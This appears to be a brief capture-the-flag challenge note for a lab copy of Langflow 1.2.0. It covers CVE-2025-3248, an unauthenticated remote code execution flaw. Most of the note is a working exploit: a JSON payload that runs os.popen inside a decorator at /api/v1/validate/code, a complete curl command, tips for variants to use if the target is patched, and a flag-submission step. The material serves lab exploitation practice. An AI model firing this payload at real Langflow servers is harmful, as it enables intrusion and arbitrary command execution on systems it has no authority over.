# langflow-old — Langflow 1.2.0 unauthenticated RCE (CVE-2025-3248)
Win: run `/readflag` (langflow uid can exec it; /flag is root 0400).
Local: `./scripts/runlocal.sh langflow-old 17851`. Known PoC: POST `/api/v1/validate/code` with
`{"code":"import os\n\n@exec(os.popen('/readflag').read())\ndef f():\n    pass\n"}` — the exception text
contains stdout. Full form: the decorator is evaluated at validation time.
Simplest live check: 
`curl -s -X POST http://$HOST/api/v1/validate/code -H 'content-type: application/json' -d '{"code":"import os\n\n@exec(os.popen(\"/readflag\").read())\ndef f():\n    pass\n"}'`
If patched, use the exec-in-default-arg / decorator variants, or the /api/v1/run flow with a Code node.
Submit: `python3 scripts/ycc.py submit langflow-old 'flag{...}'`
